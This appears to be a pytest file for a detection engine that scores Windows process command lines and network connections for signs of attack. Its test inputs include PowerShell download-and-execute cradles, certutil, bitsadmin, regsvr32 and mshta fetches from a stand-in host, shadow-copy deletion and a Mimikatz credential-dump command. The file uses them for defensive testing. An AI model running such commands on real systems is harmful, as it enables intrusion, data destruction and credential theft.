"""Process context analysis, network context analysis and the scoring ledger."""
import base64
import os
import sys
from pathlib import Path

import pytest

os.environ.setdefault("POSTGRES_URL", "sqlite://")
sys.path.insert(0, str(Path(__file__).parent.parent))

from app.services.network_analysis import analyze_connection, is_internal
from app.services.process_analysis import analyze_process
from app.services.scoring import Ledger, level_for


def pids(r):
    return {s["id"] for s in r["signals"] if s["points"] > 0}


# ── Processes ─────────────────────────────────────────────────────────────────

def test_office_spawning_shell_is_high():
    r = analyze_process("powershell.exe", "winword.exe", "powershell.exe -nop", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    assert r["level"] in ("high", "critical") and "office_child" in pids(r)


@pytest.mark.parametrize("parent", ["explorer.exe", "cmd.exe", "windowsterminal.exe", "code.exe"])
def test_ordinary_powershell_is_not_flagged(parent):
    r = analyze_process("powershell.exe", parent, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    assert r["level"] == "low" and r["score"] < 25


def test_encoded_command_is_decoded_and_scored():
    inner = "IEX (New-Object Net.WebClient).DownloadString('http://x.test/a.ps1')"
    enc = base64.b64encode(inner.encode("utf-16-le")).decode()
    r = analyze_process("powershell.exe", "cmd.exe", f"powershell.exe -NoP -W Hidden -enc {enc}")
    assert r["score"] >= 55, r["signals"]
    assert "Net.WebClient" in r["facts"]["decoded_command"]


@pytest.mark.parametrize("cmd,label", [
    ("certutil.exe -urlcache -split -f http://x.test/a.exe a.exe", "certutil"),
    ("bitsadmin /transfer j http://x.test/a.exe C:\\a.exe", "bitsadmin"),
    ("regsvr32 /s /n /u /i:http://x.test/a.sct scrobj.dll", "regsvr32"),
    ("mshta http://x.test/a.hta", "mshta"),
    ("cmd.exe /c vssadmin delete shadows /all /quiet", "backups"),
])
def test_lolbin_and_destructive_command_lines(cmd, label):
    r = analyze_process(cmd.split()[0], "explorer.exe", cmd)
    assert r["score"] >= 35, (label, r["signals"])


def test_credential_theft_is_critical_even_under_dev_tools():
    r = analyze_process("powershell.exe", "cmd.exe", "powershell -c Invoke-Mimikatz sekurlsa::logonpasswords",
                        ancestors=["node.exe", "code.exe"])
    assert r["level"] == "critical" or r["score"] >= 65


def test_dev_tool_ancestry_lowers_generic_suspicion_only():
    cmd = "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"$s = 'x'; Invoke-Expression $s\""
    plain = analyze_process("powershell.exe", "cmd.exe", cmd)
    dev = analyze_process("powershell.exe", "cmd.exe", cmd, ancestors=["node.exe", "code.exe"])
    assert plain["score"] >= 25 and dev["score"] < plain["score"] and dev["level"] == "low"


def test_system_process_impersonation():
    assert "masquerade" in pids(analyze_process("svchost.exe", "services.exe", "", r"C:\Users\bob\AppData\Local\Temp\svchost.exe"))
    assert "sys_parent" in pids(analyze_process("svchost.exe", "explorer.exe", "", r"C:\Windows\System32\svchost.exe"))
    assert "lookalike_name" in pids(analyze_process("svch0st.exe", "explorer.exe"))
    assert "lookalike_name" in pids(analyze_process("scvhost.exe", "explorer.exe"))


def test_genuine_system_process_is_clean():
    r = analyze_process("svchost.exe", "services.exe", "svchost.exe -k netsvcs", r"C:\Windows\System32\svchost.exe")
    assert r["score"] == 0


def test_odd_path_and_double_extension():
    assert "odd_path" in pids(analyze_process("payload.exe", "explorer.exe", "", r"C:\Users\bob\AppData\Local\Temp\payload.exe"))
    # Known updater names are deliberately allow-listed in these folders.
    assert "odd_path" not in pids(analyze_process("update.exe", "explorer.exe", "", r"C:\Users\bob\AppData\Local\Temp\update.exe"))
    assert "double_ext_proc" in pids(analyze_process("invoice.pdf.exe", "explorer.exe", "", r"C:\Users\bob\Downloads\invoice.pdf.exe"))


def test_webserver_and_pdf_reader_spawning_shells():
    assert "webserver_child" in pids(analyze_process("cmd.exe", "w3wp.exe", "cmd /c whoami"))
    assert "pdf_child" in pids(analyze_process("cmd.exe", "acrord32.exe", "cmd /c calc"))
    # node.exe is developer tooling, not a web-shell indicator
    assert not analyze_process("cmd.exe", "node.exe", "cmd /c dir")["score"]


# ── Network ───────────────────────────────────────────────────────────────────

def test_reverse_shell_port_is_flagged():
    assert analyze_connection("198.51.100.24", 4444)["score"] >= 40


def test_weak_port_alone_is_not_an_alert():
    assert analyze_connection("198.51.100.24", 8888)["level"] == "low"


def test_internal_traffic_is_quiet():
    assert is_internal("192.168.1.10") and is_internal("10.0.0.2") and not is_internal("198.51.100.24")
    assert analyze_connection("192.168.1.10", 445)["score"] == 0


def test_script_host_connecting_out_is_flagged_but_browser_is_not():
    assert analyze_connection("93.184.216.34", 443, process_name="powershell.exe")["score"] >= 25
    assert analyze_connection("93.184.216.34", 443, process_name="chrome.exe")["score"] == 0
    assert analyze_connection("93.184.216.34", 443, process_name="WINWORD.EXE")["score"] == 0
    assert analyze_connection("93.184.216.34", 9999, process_name="winword.exe")["score"] >= 25


def test_beaconing_detected():
    r = analyze_connection("93.184.216.34", 8443, process_name="svchost.exe",
                           beacon={"count": 8, "mean_interval": 30.0, "cv": 0.04})
    assert "beacon" in pids(r)
    jittery = analyze_connection("93.184.216.34", 8443, beacon={"count": 8, "mean_interval": 30.0, "cv": 0.8})
    assert "beacon" not in pids(jittery)


def test_ip_blocklist_forces_critical():
    r = analyze_connection("203.0.113.66", 443)
    assert r["score"] == 100.0 and r["level"] == "critical"


def test_tor_and_smb_to_internet():
    assert "port" in pids(analyze_connection("93.184.216.34", 9050))
    assert "port" in pids(analyze_connection("93.184.216.34", 445))


# ── Ledger ────────────────────────────────────────────────────────────────────

def test_ledger_caps_floor_scale_and_duplicates():
    led = Ledger(caps={"a": 30})
    led.add("x1", "a", 25, "one")
    led.add("x2", "a", 25, "two")
    led.add("x1", "a", 99, "duplicate ignored")
    assert led.score() == 30.0                      # category capped at 30
    led.scale(("a",), 0.5)
    assert led.score() == 15.0
    led.force_min(80.0, "known bad")
    assert led.score() == 80.0 and led.level() == "critical"
    assert "known bad" in led.reasoning()


def test_info_signals_never_add_points_and_levels():
    led = Ledger()
    led.add("i", "a", 50, "just context", kind="info")
    assert led.score() == 0.0
    assert [level_for(s) for s in (0, 24.9, 25, 55, 80)] == ["low", "low", "moderate", "high", "critical"]
